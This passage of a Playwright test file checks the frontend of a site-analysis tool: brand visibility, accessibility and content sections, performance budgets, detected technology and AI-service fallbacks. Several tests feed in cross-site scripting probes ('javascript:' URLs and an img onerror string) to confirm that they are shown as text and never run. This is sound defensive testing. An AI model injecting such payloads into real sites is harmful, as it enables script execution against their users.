            {**first, 'page': {'url': 'https://acme.example/speed', 'verdict': 'yes'}},
            {**second, 'page': {'url': 'javascript:window.__pwned=true', 'verdict': 'no'}}]}}


def test_each_question_says_whether_the_brands_own_page_answers_it(page):
    open_visibility(page, vis_payload([with_own_pages()]))
    card = page.locator('.vis-card').inner_text()
    assert 'Your pages answer 1 of 2 questions checked.' in card and 'it can be wrong' in card
    first, second = page.locator('.vis-answer').nth(0), page.locator('.vis-answer').nth(1)
    assert 'Your site: answered on /speed' in first.locator('summary').inner_text()  # seen without opening it
    assert 'the page we checked' in second.locator('summary').inner_text()
    first.locator('summary').click()
    second.locator('summary').click()
    assert first.locator('a', has_text='https://acme.example/speed').get_attribute('href') == 'https://acme.example/speed'
    assert 'give it a page of its own' in second.inner_text()
    assert second.locator('a').count() == 0 and page.evaluate('window.__pwned') is None  # only a web address is a link
    assert violations(page) == []


def test_a_question_your_page_leaves_open_says_what_the_cited_pages_do(page):
    brand = with_own_pages()
    first, second = brand['latest']['answers']
    second['page'] = {'url': 'https://acme.example/speed', 'verdict': 'no', 'lacks': ['prices'], 'cited': [
        {'url': 'https://reviews.example/best', 'verdict': 'yes', 'gives': ['prices', 'compares', '<b>made up</b>']},
        {'url': 'javascript:window.__pwned=true', 'verdict': 'yes'}]}
    open_visibility(page, vis_payload([brand]))
    answer = page.locator('.vis-answer').nth(1)
    assert 'A page it cited does answer it' in answer.locator('summary').inner_text()
    answer.locator('summary').click()
    text = answer.inner_text()
    assert 'reviews.example answers this. It gives prices and a side-by-side comparison. Your page does not give prices.' in text
    assert 'made up' not in text and answer.locator('li a').count() == 1
    assert page.evaluate('window.__pwned') is None and violations(page) == []


def test_a_brand_with_no_page_check_looks_as_before(page):
    open_visibility(page, vis_payload([VIS_BRAND]))
    assert 'Your site:' not in page.locator('.vis-card').inner_text()
    assert page.locator('.vis-pages').count() == 0


def with_roles(*roles):
    latest = VIS_BRAND['latest']
    first = latest['answers'][0]
    return {**VIS_BRAND, 'latest': {**latest, 'answers': [
        {**first, 'question': f'Question number {number}?', 'role': role} for number, role in enumerate(roles)]}}


def test_each_answer_that_names_the_brand_says_how(page):
    open_visibility(page, vis_payload([with_roles('recommended', 'recommended', 'criticised', 'different', 'unclear',
                                                  'mentioned', None)]))
    card = page.locator('.vis-card').inner_text()
    assert ('In the 6 answers that name you: 2 recommend you, 1 only mentions you, 1 advises against you, 1 may be about '
            'another company with your name, 1 is unclear.') in card
    assert 'so it can be wrong' in card and 'Named in 2 of 4 answers' in card
    labels = [page.locator('.vis-answer summary').nth(n).inner_text() for n in range(7)]  # seen without opening
    assert 'Advised against' in labels[2] and 'May be another company' in labels[3] and 'Only mentioned' in labels[5]
    assert page.locator('.vis-answer').nth(6).locator('.vis-verdict').count() == 1  # not judged: only "Named"
    assert violations(page) == []


def test_one_judged_answer_is_put_in_the_singular(page):
    open_visibility(page, vis_payload([with_roles('criticised')]))
    assert 'The answer that names you advises against you.' in page.locator('.vis-card').inner_text()


def with_names(recommended=(), criticised=(), also_named=()):
    lists = {'recommended': recommended, 'criticised': criticised, 'alsoNamed': also_named}
    return {**VIS_BRAND, 'latest': {**VIS_BRAND['latest'],
                                    **{key: [{'name': n, 'count': 2} for n in names] for key, names in lists.items()}}}


def test_names_are_listed_by_how_the_answers_treat_them(page):
    open_visibility(page, vis_payload([with_names(['Globex'], ['Hooli'], ['Initech'])]))
    card = page.locator('.vis-card')
    listed = [card.locator(f'h4:has-text("{title}") + ul').inner_text()
              for title in ('Recommended in these answers', 'Advised against in these answers', 'Also named in these answers')]
    assert listed == ['Globex (2)', 'Hooli (2)', 'Initech (2)']
    assert 'advised against is judged by an AI model' in card.inner_text()
    assert violations(page) == []


def test_names_nothing_judged_are_not_called_recommended(page):
    open_visibility(page, vis_payload([with_names(also_named=['Globex'])]))
    card = page.locator('.vis-card').inner_text()
    assert 'Also named in these answers' in card and 'Globex (2)' in card
    assert 'Recommended in these answers' not in card and 'judged by an AI model' not in card


def test_the_visibility_section_has_no_axe_violations(page):
    open_visibility(page, vis_payload([VIS_BRAND]))
    page.locator('.vis-answer summary').nth(0).click()
    assert violations(page) == []


def test_suggested_questions_fill_the_editor_and_saving_posts_what_you_approved(page):
    open_visibility(page, vis_payload([]))
    stub_json(page, '**/visibility/draft', {'name': 'Acme', 'url': 'https://acme.example/',
                                            'questions': ['What is the best speed checker?', 'How do I speed up my shop?']})
    page.fill('#visibility-new-url', 'https://acme.example/')
    page.click('text=Suggest questions')
    page.wait_for_selector('.vis-editor')
    assert page.input_value('#vis-new-name') == 'Acme' and page.input_value('#vis-new-q1') == 'How do I speed up my shop?'
    assert violations(page) == []
    posted = []
    page.route('**/visibility', lambda route: (
        posted.append(route.request.post_data),
        route.fulfill(status=201, content_type='application/json', body='{"id": 7}'))
        if route.request.method == 'POST' else route.fulfill(content_type='application/json',
                                                             body=json.dumps(vis_payload([VIS_BRAND]))))
    page.fill('#vis-new-q1', 'Which service makes shops faster?')
    page.fill('#vis-new-aliases', 'Acme Analyzer, AcmeSpeed')
    page.click('text=Start tracking')
    page.wait_for_selector('.vis-card')
    body = json.loads(posted[0])
    assert body['questions'] == ['What is the best speed checker?', 'Which service makes shops faster?']
    assert body['aliases'] == ['Acme Analyzer', 'AcmeSpeed'] and body['enabled'] is True


def test_a_refused_question_is_explained_in_the_editor(page):
    open_visibility(page, vis_payload([]))
    page.click('text=Write my own')
    page.route('**/visibility', lambda route: route.fulfill(
        status=400, content_type='application/json', body='{"error": "That question mentions your brand."}')
        if route.request.method == 'POST' else route.continue_())
    page.click('text=Start tracking')
    page.wait_for_selector('text=mentions your brand')
    assert page.locator('.vis-editor').count() == 1             # still open, with what was typed


def test_run_now_posts_and_a_running_check_disables_the_button(page):
    open_visibility(page, vis_payload([VIS_BRAND]))
    started = []
    page.route('**/visibility/7/run', lambda route: (
        started.append(route.request.method), route.fulfill(status=202, content_type='application/json', body='{}')))
    stub_json(page, '**/visibility', vis_payload([{**VIS_BRAND, 'running': True}]))
    page.click('button[aria-label="Run now: Acme"]')
    page.wait_for_selector('text=Checking now')
    assert started == ['POST'] and page.is_disabled('button[aria-label="Run now: Acme"]')


def test_without_a_key_the_section_says_so_and_disables_what_needs_it(page):
    open_visibility(page, vis_payload([VIS_BRAND], available=False))
    assert 'need an OpenAI API key' in page.inner_text('#visibilityList')
    assert page.is_disabled('button[aria-label="Run now: Acme"]') and page.is_disabled('text=Suggest questions')


def test_the_section_is_hidden_when_the_feature_is_off(page):
    stub_json(page, '**/visibility', vis_payload([], enabled=False))
    page.reload()
    page.wait_for_selector('#tab-visibility', state='hidden')  # no tab for a feature that is off
    page.click('#tab-dashboard')
    page.wait_for_selector('#visibilitySection', state='hidden')


# ---- the accessibility audit on the results page

A11Y_RESULT = {
    **FULL_RESULT,
    'a11y': {'score': 44, 'checks': [
        {'id': 'a11y_image-alt', 'label': 'Images must have alternative text', 'status': 'fail',
         'detail': '3 elements affected, for example img.hero. Impact: critical. How to fix: https://dequeuniversity.com/x'},
        {'id': 'a11y_region', 'label': 'All page content should be contained by landmarks', 'status': 'warn',
         'detail': '4 elements affected. Impact: moderate.'},
        {'id': 'a11y_html-has-lang', 'label': '<html> element must have a lang attribute', 'status': 'pass',
         'detail': 'No problems found.'},
    ]},
}


def overall_score(page):
    return page.inner_text('.overall-pill strong')


def test_the_results_show_an_accessibility_ring_and_section_with_the_caveat(page):
    run_analysis(page, A11Y_RESULT)
    assert 'Accessibility' in page.inner_text('.score-meters') and '44' in page.inner_text('.score-meters')
    section = page.locator('.seo-section', has_text='Accessibility checks')
    assert section.count() == 1
    text = section.inner_text()
    assert 'Images must have alternative text' in text and 'Impact: critical' in text
    assert 'not proof that the page is accessible' in text and 'keyboard and screen-reader testing' in text
    assert page.locator('.score-meters .meter-row').count() == 4  # SEO, GEO, PageSpeed (n/a here) and Accessibility


def test_the_accessibility_score_does_not_change_the_headline_number(page):
    run_analysis(page, FULL_RESULT)
    without = overall_score(page)
    run_analysis(page, A11Y_RESULT)
    assert overall_score(page) == without


def test_a_result_without_the_audit_shows_no_accessibility_meter_or_section(page):
    run_analysis(page, FULL_RESULT)
    assert page.locator('.score-meters .meter-row').count() == 3
    assert 'Accessibility' not in page.inner_text('#result')


CONTENT_RESULT = {
    **FULL_RESULT,
    'content': {'pageType': 'service', 'checks': [
        {'id': 'content_specific', 'label': 'Concrete details', 'status': 'warn',
         'detail': 'AI judgment (Jev 1.16): 8% likely the text gives concrete details.'},
        {'id': 'content_title', 'label': 'Title says what the page is', 'status': 'pass',
         'detail': 'AI judgment (Jev 1.16): 96% likely the title says what this page in particular is about.'},
    ]},
}


def test_the_content_section_says_who_judged_it_and_stays_out_of_the_counts(page):
    run_analysis(page, FULL_RESULT)
    counts, overall = page.locator('.count-pill').all_inner_texts(), overall_score(page)
    assert page.locator('.seo-section', has_text='Content quality').count() == 0
    run_analysis(page, CONTENT_RESULT)
    text = page.locator('.seo-section', has_text='Content quality').inner_text()
    assert 'Concrete details' in text and 'can be wrong' in text and 'change no score' in text
    assert 'reads this page as a service page' in text
    assert page.locator('.count-pill').all_inner_texts() == counts and overall_score(page) == overall
    assert violations(page) == []


def test_a_page_that_was_not_the_one_asked_for_is_said_at_the_top(page):
    run_analysis(page, FULL_RESULT)
    assert page.locator('.partial-banner').count() == 0
    problem = {'kind': 'not_found', 'message': 'This looks like <img src=x onerror=window.__pwned=true> nothing.'}
    run_analysis(page, {**FULL_RESULT, 'pageProblem': problem, 'recommendations': [], 'recommendationsStatus': 'page_problem'})
    assert 'This looks like <img' in page.inner_text('.partial-banner')
    assert 'No AI recommendations were written, because this does not look like the page itself.' in page.inner_text('#result')
    assert page.locator('.partial-banner img').count() == 0 and page.evaluate('window.__pwned') is None
    assert violations(page) == []


def test_advice_that_code_alone_counted_is_not_called_a_judgment(page):
    counted = {'pageType': None, 'checks': [
        {'id': 'content_link_text', 'label': 'Link wording', 'status': 'warn',
         'detail': '1 of 2 links say little on their own: "<img src=x onerror=window.__pwned=true>".'}]}
    run_analysis(page, {**FULL_RESULT, 'content': counted})
    text = page.locator('.seo-section', has_text='Content quality').inner_text()
    assert 'counted by code' in text and 'AI' not in text
    assert page.evaluate('window.__pwned') is None
    assert violations(page) == []


def test_the_ai_search_section_says_what_was_left_out_for_this_kind_of_page(page):
    run_analysis(page, FULL_RESULT)
    section = page.locator('.seo-section', has_text='GEO/AEO checks')
    assert 'left out of the score' not in section.inner_text()
    skipped = {'pageType': 'homepage', 'labels': ['Author attribution', '<img src=x onerror=window.__pwned=true>']}
    run_analysis(page, {**FULL_RESULT, 'geo': {**FULL_RESULT['geo'], 'notScored': skipped}})
    text = section.inner_text()
    assert 'read this page as a homepage' in text and 'can be wrong' in text
    assert 'left out of the score: Author attribution, <img' in text
    assert section.locator('img').count() == 0 and page.evaluate('window.__pwned') is None
    assert violations(page) == []


def test_the_accessibility_findings_count_in_the_summary_and_the_page_has_no_axe_violations(page):
    run_analysis(page, A11Y_RESULT)
    counts = page.inner_text('.result-summary-counts')
    assert '2 failing' in counts and '2 warnings' in counts and '3 passing' in counts   # SEO 1/1/1 + accessibility 1/1/1, minus GEO's pass
    assert violations(page) == []


def test_a_tracked_row_does_not_repeat_the_scores_the_overview_shows(page):
    stub_json(page, '**/tracked', [{'id': 5, 'url': 'https://tracked.example', 'frequency': 'daily', 'webhookUrl': None,
                                    'lastRunAt': None, 'lastStatus': 'ok', 'lastError': None,
                                    'scoreHistory': [{'seoScore': 80, 'geoScore': 70, 'pagespeedScore': 90, 'a11yScore': 61}]}])
    page.reload()
    page.click('#tab-dashboard')
    page.wait_for_selector('text=tracked.example')
    assert page.locator('#trackedList .score-badges').count() == 0
    assert '61' not in page.inner_text('#trackedList')


# ---- performance budgets under a tracked URL

BUDGET_ROW = {'id': 5, 'url': 'https://tracked.example', 'frequency': 'daily', 'webhookUrl': None, 'lastRunAt': None,
              'lastStatus': 'ok', 'lastError': None, 'scoreHistory': [],
              'budget': {'lcp': 2500, 'seo': 90, 'inp': 200},
              'budgetStatus': [
                  {'key': 'lcp', 'label': 'Largest Contentful Paint', 'kind': 'max', 'limit': 2500, 'limitText': 'at most 2500 ms',
                   'actual': 3400, 'actualText': '3400 ms', 'over': True},
                  {'key': 'seo', 'label': 'SEO score', 'kind': 'min', 'limit': 90, 'limitText': 'at least 90',
                   'actual': 70, 'actualText': '70', 'over': True},
                  {'key': 'inp', 'label': 'Interaction to Next Paint', 'kind': 'max', 'limit': 200, 'limitText': 'at most 200 ms',
                   'actual': None, 'actualText': None, 'over': None}]}


def open_budget(page, row=BUDGET_ROW):
    stub_json(page, '**/tracked', [row])
    page.reload()
    page.click('#tab-dashboard')
    page.wait_for_selector('text=tracked.example')
    page.click('details.budget summary')
    page.wait_for_selector('.budget-form')


def test_the_budget_panel_says_over_under_within_or_not_measured_in_words(page):
    open_budget(page)
    assert 'Performance budget (2 over)' in page.inner_text('details.budget summary')
    rows = [r.split('\t') for r in page.locator('details.budget tbody tr').all_inner_texts()]
    assert rows == [['Largest Contentful Paint', 'at most 2500 ms', '3400 ms', 'Over'],
                    ['SEO score', 'at least 90', '70', 'Under'],
                    ['Interaction to Next Paint', 'at most 200 ms', 'n/a', 'Not measured']]
    assert page.input_value('#budget-5-lcp') == '2500' and page.input_value('#budget-5-cls') == ''
    assert violations(page) == []


def test_a_closed_budget_panel_adds_no_buttons_to_the_list(page):
    stub_json(page, '**/tracked', [BUDGET_ROW])
    page.reload()
    page.click('#tab-dashboard')
    page.wait_for_selector('text=tracked.example')
    assert page.locator('details.budget button').count() == 0


def test_googles_limits_fill_the_three_vitals_and_clear_all_empties_the_form(page):
    open_budget(page, {**BUDGET_ROW, 'budget': {}, 'budgetStatus': []})
    page.click('button[aria-label^="Use Google"]')
    assert [page.input_value(f'#budget-5-{k}') for k in ('lcp', 'cls', 'inp')] == ['2500', '0.1', '200']
    page.click('text=Clear all')
    assert [page.input_value(f'#budget-5-{k}') for k in ('lcp', 'cls', 'inp')] == ['', '', '']


def test_saving_puts_the_typed_limits_and_the_panel_stays_open_afterwards(page):
    open_budget(page, {**BUDGET_ROW, 'budget': {}, 'budgetStatus': []})
    sent = []
    page.route('**/tracked/5/budget', lambda route: (
        sent.append(route.request.post_data), route.fulfill(content_type='application/json', body='{"budget": {}, "status": []}')))
    page.fill('#budget-5-lcp', '2500')
    page.fill('#budget-5-seo', '80')
    page.click('text=Save budget')
    page.wait_for_selector('.budget-form')
    limits = json.loads(sent[0])['limits']
    assert limits['lcp'] == '2500' and limits['seo'] == '80' and limits['cls'] == ''
    assert page.locator('details.budget').get_attribute('open') is not None          # still open after the list redrew


def test_a_refused_limit_is_explained_and_nothing_closes(page):
    open_budget(page, {**BUDGET_ROW, 'budget': {}, 'budgetStatus': []})
    page.route('**/tracked/5/budget', lambda route: route.fulfill(
        status=400, content_type='application/json', body='{"error": "Largest Contentful Paint: use a value from 100 to 60000 ms."}'))
    page.fill('#budget-5-lcp', '5')
    page.click('text=Save budget')
    page.wait_for_selector('text=use a value from 100 to 60000 ms')
    assert page.locator('.budget-form').count() == 1 and page.input_value('#budget-5-lcp') == '5'


def test_a_budget_that_is_all_within_says_so_in_its_summary(page):
    within = {**BUDGET_ROW, 'budgetStatus': [{**BUDGET_ROW['budgetStatus'][0], 'actual': 2000, 'actualText': '2000 ms', 'over': False}]}
    stub_json(page, '**/tracked', [within])
    page.reload()
    page.click('#tab-dashboard')
    page.wait_for_selector('text=tracked.example')
    assert 'Performance budget (all within)' in page.inner_text('details.budget summary')


# ---- the technology the page appears to use

TECH_RESULT = {**FULL_RESULT, 'technology': [
    {'name': 'WordPress', 'category': 'CMS', 'evidence': 'generator tag'},
    {'name': '<img src=x onerror=window.__pwned=true>', 'category': 'Hosting / CDN', 'evidence': 'Server header'}]}


def test_the_results_name_the_detected_technology_with_a_caution_and_show_it_as_text(page):
    run_analysis(page, TECH_RESULT)
    note = page.inner_text('.tech-note')
    assert note.startswith('Appears to be built with: WordPress (CMS), <img src=x onerror=window.__pwned=true> (Hosting / CDN).')
    assert 'can be wrong' in note
    assert page.locator('.tech-note img').count() == 0 and page.evaluate('window.__pwned') is None
    assert violations(page) == []


def test_no_technology_line_when_nothing_was_detected_or_for_older_reports(page):
    run_analysis(page, FULL_RESULT)
    assert page.locator('.tech-note').count() == 0
    run_analysis(page, {**FULL_RESULT, 'technology': []})
    assert page.locator('.tech-note').count() == 0


# ---- when the AI service cannot answer

def recs_text(page):
    return page.inner_text('.recommendations')


def test_empty_recommendations_say_why_by_reason(page):
    cases = [('unavailable', 'The AI service is unavailable right now'),
             ('not_configured', 'turned off on this server (no OpenAI API key is set)'),
             ('spend_cap', 'limit on AI use has been reached')]
    for status, text in cases:
        run_analysis(page, {**FULL_RESULT, 'recommendations': [], 'recommendationsStatus': status})
        shown = recs_text(page)
        assert text in shown and 'scores and checks above are not affected' in shown
        assert 'everything passed' not in shown and page.locator('.recommendations [role=status]').count() == 1


def test_a_real_all_clear_and_an_older_report_are_worded_differently(page):
    run_analysis(page, {**FULL_RESULT, 'recommendations': [], 'recommendationsStatus': None})
    assert 'the AI found nothing that needs fixing' in recs_text(page) and 'unavailable' not in recs_text(page)
    run_analysis(page, {**FULL_RESULT, 'recommendations': []})        # made before the reason was kept
    assert 'either everything passed, or the AI service was not available' in recs_text(page)


def test_recommendations_still_show_normally_when_there_are_some(page):
    run_analysis(page, {**FULL_RESULT, 'recommendationsStatus': None})
    assert 'Compress images' in recs_text(page) and 'unavailable' not in recs_text(page)


def test_the_unavailable_message_has_no_axe_violations(page):
    run_analysis(page, {**FULL_RESULT, 'recommendations': [], 'recommendationsStatus': 'unavailable'})
    assert violations(page) == []


def test_a_comparison_without_its_ai_text_says_why(page):
    site = {'url': 'https://a.example', 'result': FULL_RESULT}
    stub_json(page, '**/compare', {'jobId': 3, 'status': 'queued'}, 202)
    stub_json(page, '**/jobs/3', {'jobId': 3, 'status': 'done', 'result': {
        'results': [site, {**site, 'url': 'https://b.example'}], 'summary': None, 'summaryStatus': 'unavailable'}})
    choose_tab(page, 'compare')
    page.fill('#compareUrls', 'https://a.example, https://b.example')
    page.click('#compareForm button[type=submit]')
    page.wait_for_selector('text=no written comparison')
    assert 'The AI service is unavailable right now' in page.inner_text('#compareResult')
